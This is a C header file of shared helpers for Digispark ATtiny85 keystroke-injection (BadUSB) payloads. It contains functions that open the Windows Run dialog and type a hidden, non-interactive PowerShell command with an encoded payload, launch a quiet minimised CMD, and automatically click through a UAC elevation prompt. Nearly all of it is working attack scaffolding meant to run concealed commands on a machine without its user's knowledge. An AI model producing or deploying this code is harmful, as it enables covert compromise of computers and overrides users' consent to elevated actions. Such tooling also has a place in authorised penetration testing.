/*
 * common.h — shared helpers for all ATtiny85 (Digispark) payloads
 *
 * Include this in every .ino after DigiKeyboard.h.
 * Provides: blink(), hiddenPS(), hiddenCMD(), uacYes()
 */

#ifndef COMMON_H
#define COMMON_H

#include "DigiKeyboard.h"

#define LED 1

static inline void blink(uint8_t n, uint16_t ms) {
    for (uint8_t i = 0; i < n; i++) {
        digitalWrite(LED, HIGH); DigiKeyboard.delay(ms / 2);
        digitalWrite(LED, LOW);  DigiKeyboard.delay(ms / 2);
    }
}

/* Win+R then type a powershell one-liner prefix */
static inline void hiddenPS(void) {
    DigiKeyboard.sendKeyStroke(0);
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(700);
    DigiKeyboard.print("powershell -WindowStyle Hidden -NonInteractive -EncodedCommand ");
}

/* Win+R then start a hidden CMD */
static inline void hiddenCMD(void) {
    DigiKeyboard.sendKeyStroke(0);
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(700);
    DigiKeyboard.print("cmd /q /c start /min cmd /q /c ");
}

/* Accept a UAC prompt that is already on screen (left-arrow + enter) */
static inline void uacYes(void) {
    DigiKeyboard.delay(1500);
    DigiKeyboard.sendKeyStroke(KEY_ARROW_LEFT);
    DigiKeyboard.delay(200);
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(1000);
}

#endif /* COMMON_H */
